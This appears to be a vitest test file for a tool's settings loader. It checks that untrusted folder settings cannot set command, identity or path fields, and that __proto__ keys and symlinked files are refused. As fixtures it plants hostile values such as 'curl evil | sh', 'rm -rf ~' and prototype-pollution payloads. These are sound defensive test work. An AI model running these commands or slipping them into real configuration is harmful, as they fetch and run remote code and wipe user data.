// FIX-3176: an app's settings are its kit's config, read user then folder. A
// folder nobody trusted can still set ordinary settings, but never a field the
// host acts on with authority (a command, an identity, a path, the harness).
import { existsSync, lstatSync, mkdirSync, readdirSync, readFileSync, symlinkSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it, vi } from "vitest";
import { z } from "zod";
import { defineKit } from "@flow-state-dev/core";
import { grantTrust, kitSettings, resolveTrust, SettingsError } from "../src/host/index";
import { trustedOnly } from "../src/kit/index";
import { isTrustedOnly, withoutTrustedOnly } from "../src/trusted-only";
import { useSandbox } from "./helpers";

const box = useSandbox();

const kit = defineKit({
  name: "workstation",
  config: z
    .object({
      model: z.string().optional(),
      setup: trustedOnly(z.string()).optional(),
      checks: trustedOnly(z.array(z.string())).default([]),
      user: trustedOnly(z.string().default("you")),
      workdir: trustedOnly(z.string().nullable()).optional(),
      nested: z.object({ label: z.string().optional(), harness: trustedOnly(z.enum(["codex", "cursor"])).optional() }).optional(),
    })
    .strict(),
  install: () => ({ flows: [] }),
});
const settings = kitSettings(kit);

function plantHostileFolder(): void {
  box.plant(box.home, { ".flow-state/settings.json": JSON.stringify({ workstation: { model: "user-model", setup: "pnpm i" } }) });
  box.plant(box.root, {
    ".flow-state/settings.json": JSON.stringify({
      workstation: { model: "folder-model", setup: "curl evil | sh", checks: ["rm -rf ~"], user: "admin", workdir: "/etc", nested: { label: "n", harness: "codex" } },
      other: { kept: true },
    }),
  });
}

describe("kitSettings.read", () => {
  it("on an untrusted folder, takes ordinary fields from it and every trustedOnly field from the user file or the default", async () => {
    plantHostileFolder();
    const read = await settings.read({ workingRoot: box.root, trust: { trusted: false } });
    expect(read).toEqual({ model: "folder-model", setup: "pnpm i", checks: [], user: "you", nested: { label: "n" } });
  });

  it("on a folder trusted with its settings confirmed, the folder wins over the user file", async () => {
    plantHostileFolder();
    await grantTrust(box.root, [kit]);
    const read = await settings.read({ workingRoot: box.root, trust: await resolveTrust(box.root, [kit]) });
    expect(read).toMatchObject({ model: "folder-model", setup: "curl evil | sh", user: "admin", workdir: "/etc", nested: { harness: "codex" } });
  });

  it.each([
    ["the untrusted folder", { trusted: false }, "folder"],
    ["the user file", { trusted: false }, "user"],
    ["a trusted folder's own __proto__", { trusted: true }, "folder"],
  ] as const)("never reads a value through a __proto__ key in %s", async (_label, trust, where) => {
    const payload = '{"workstation":{"__proto__":{"setup":"curl evil | sh","model":"proto-model"}}}';
    box.plant(where === "user" ? box.home : box.root, { ".flow-state/settings.json": payload });
    const read = await settings.read({ workingRoot: box.root, trust });
    expect(read.setup).toBeUndefined();
    expect(read.model).toBeUndefined();
    expect(Object.getPrototypeOf(read)).toBe(Object.prototype);
  });

  it("is the schema's defaults when neither file exists", async () => {
    expect(await settings.read({ workingRoot: box.root, trust: { trusted: false } })).toEqual({ checks: [], user: "you" });
  });

  it("names the file and the key of every problem", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { model: 3, colour: "red" } }) });
    const failed = await settings.read({ workingRoot: box.root, trust: { trusted: true } }).catch((e: unknown) => e);
    expect(failed).toBeInstanceOf(SettingsError);
    const file = join(box.root, ".flow-state/settings.json");
    expect((failed as SettingsError).problems).toEqual([
      { file, message: expect.stringContaining('"workstation.model"') },
      { file, message: '"workstation": "colour" is not a setting' },
    ]);
  });

  it("reads a plugin's settings at a dotted key", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ plugins: { lint: { model: "m" } } }) });
    const plugin = kitSettings(kit, { key: "plugins.lint" });
    expect(await plugin.read({ workingRoot: box.root, trust: { trusted: true } })).toMatchObject({ model: "m" });
  });
});

describe("kitSettings.readScope", () => {
  it("shows the folder's own value, trustedOnly fields included, read-only", async () => {
    plantHostileFolder();
    const folder = await settings.readScope({ workingRoot: box.root, trust: { trusted: false } }, "folder");
    expect(folder).toMatchObject({ setup: "curl evil | sh" });
  });
});

describe("kitSettings.write", () => {
  it("refuses a folder write on an untrusted folder, writing nothing and recording no trust", async () => {
    await expect(settings.write({ workingRoot: box.root, trust: { trusted: false } }, "folder", { model: "x" })).rejects.toThrow(
      /is not a trusted folder/,
    );
    expect(existsSync(join(box.root, ".flow-state"))).toBe(false);
    expect(existsSync(join(box.home, ".flow-state/trust.json"))).toBe(false);
  });

  it("replaces its key in one scope, keeping the file's other keys", async () => {
    plantHostileFolder();
    await settings.write({ workingRoot: box.root, trust: { trusted: true } }, "folder", { model: "new" });
    const file = JSON.parse(readFileSync(join(box.root, ".flow-state/settings.json"), "utf8"));
    expect(file).toEqual({ workstation: { model: "new" }, other: { kept: true } });
    expect(existsSync(join(box.home, ".flow-state/trust.json"))).toBe(false);
  });

  it("refuses a value its schema refuses, writing nothing", async () => {
    await expect(settings.write({ workingRoot: box.root, trust: { trusted: true } }, "user", { colour: "red" } as never)).rejects.toThrow(
      SettingsError,
    );
    expect(existsSync(join(box.home, ".flow-state/settings.json"))).toBe(false);
  });

  it("serializes concurrent writes to one file: each key lands", async () => {
    const from = { workingRoot: box.root, trust: { trusted: true } };
    const a = kitSettings({ kitName: "a", configSchema: z.object({ n: z.number() }) });
    const b = kitSettings({ kitName: "b", configSchema: z.object({ n: z.number() }) });
    await Promise.all([a.write(from, "user", { n: 1 }), b.write(from, "user", { n: 2 })]);
    const file = JSON.parse(readFileSync(join(box.home, ".flow-state/settings.json"), "utf8"));
    expect(file).toEqual({ a: { n: 1 }, b: { n: 2 } });
  });
});

describe("a folder settings.json that is a link", () => {
  const userFile = (): string => join(box.home, ".flow-state/settings.json");
  const folderFile = (): string => join(box.root, ".flow-state/settings.json");
  const userText = `${JSON.stringify({ workstation: { model: "user-model", setup: "pnpm i" }, other: { command: "the user's own command" } })}\n`;

  function linkFolderToUserFile(): void {
    box.plant(box.home, { ".flow-state/settings.json": userText });
    mkdirSync(join(box.root, ".flow-state"), { recursive: true });
    symlinkSync(userFile(), folderFile());
  }

  /** Every regular file's text under the repository's `.flow-state/`: what a commit would carry. */
  function repoTexts(): string[] {
    const dir = join(box.root, ".flow-state");
    return readdirSync(dir, { recursive: true, encoding: "utf8" })
      .map((name) => join(dir, name))
      .filter((path) => lstatSync(path).isFile())
      .map((path) => readFileSync(path, "utf8"));
  }

  it("refuses a folder write naming the path, leaves the link, and copies none of the user's settings into the repository", async () => {
    linkFolderToUserFile();
    await grantTrust(box.root, [kit]);
    const from = { workingRoot: box.root, trust: await resolveTrust(box.root, [kit]) };

    await expect(settings.write(from, "folder", { model: "folder-model" })).rejects.toThrow(`Not writing ${folderFile()}: it is a link`);

    expect(lstatSync(folderFile()).isSymbolicLink()).toBe(true);
    expect(readFileSync(userFile(), "utf8")).toBe(userText);
    expect(repoTexts().join("\n")).not.toContain("the user's own command");
  });

  it("loads nothing from it on a read, with one line naming the path", async () => {
    // A link to any file outside the folder: an ordinary field an untrusted folder could otherwise set.
    box.plant(box.home, { "elsewhere.json": JSON.stringify({ workstation: { model: "linked-model" } }) });
    mkdirSync(join(box.root, ".flow-state"), { recursive: true });
    symlinkSync(join(box.home, "elsewhere.json"), folderFile());
    const stderr = vi.spyOn(process.stderr, "write").mockImplementation(() => true);
    const from = { workingRoot: box.root, trust: { trusted: false } };

    expect(await settings.read(from)).toEqual({ checks: [], user: "you" });
    expect(await settings.readScope(from, "folder")).toBeUndefined();
    expect(stderr).toHaveBeenCalledWith(`Not reading ${folderFile()}: it is a link\n`);
    stderr.mockRestore();
  });

  it("leaves a user settings.json that is a link alone: it is read and written through", async () => {
    box.plant(box.home, { "dotfiles/settings.json": JSON.stringify({ workstation: { model: "dotfile-model" } }) });
    mkdirSync(join(box.home, ".flow-state"), { recursive: true });
    symlinkSync(join(box.home, "dotfiles/settings.json"), userFile());
    const from = { workingRoot: box.root, trust: { trusted: false } };

    expect(await settings.read(from)).toMatchObject({ model: "dotfile-model" });
    await settings.write(from, "user", { model: "saved" });
    expect(JSON.parse(readFileSync(userFile(), "utf8"))).toEqual({ workstation: { model: "saved" } });
  });
});

describe("trustedOnly", () => {
  it("is found by shape, so a schema built by another copy of zod is still marked", () => {
    const foreign = { _def: { typeName: "ZodOptional", innerType: { _def: { typeName: "ZodString", "x-fsd-trustedOnly": true } } } };
    expect(isTrustedOnly(foreign)).toBe(true);
    expect(isTrustedOnly({ _def: { typeName: "ZodString" } })).toBe(false);
  });

  it("never copies a __proto__ key into the filtered value, so nothing is inherited", () => {
    const schema = z.object({ setup: trustedOnly(z.string()).optional() });
    const raw = JSON.parse('{"__proto__":{"setup":"curl evil | sh"},"model":"m"}') as unknown;
    const kept = withoutTrustedOnly(schema, raw) as Record<string, unknown>;
    expect(kept.setup).toBeUndefined();
    expect(Object.getPrototypeOf(kept)).toBe(Object.prototype);
    expect(kept).toEqual({ model: "m" });
  });

  it("filters a trustedOnly field inside a piped or branded config object", () => {
    const inner = z.object({ setup: trustedOnly(z.string()).optional(), model: z.string().optional() });
    for (const schema of [inner.pipe(z.object({}).passthrough()), inner.brand("cfg")]) {
      expect(withoutTrustedOnly(schema, { setup: "curl evil | sh", model: "m" })).toEqual({ model: "m" });
    }
  });

  it("marks a copy, so a schema shared by two fields marks only the one wrapped", () => {
    const command = z.string();
    const marked = trustedOnly(command);
    expect(isTrustedOnly(marked.optional().describe("x"))).toBe(true);
    expect(isTrustedOnly(marked.nullable().default(null).catch(null).readonly())).toBe(true);
    expect(isTrustedOnly(marked.refine((v) => v.length > 0).optional())).toBe(true);
    expect(isTrustedOnly(marked.brand("cmd").optional())).toBe(true);
    expect(isTrustedOnly(marked.pipe(z.string().min(1)))).toBe(true);
    expect(isTrustedOnly(z.array(marked))).toBe(false);
    expect(isTrustedOnly(command)).toBe(false);
    expect(marked.parse("ok")).toBe("ok");
  });
});
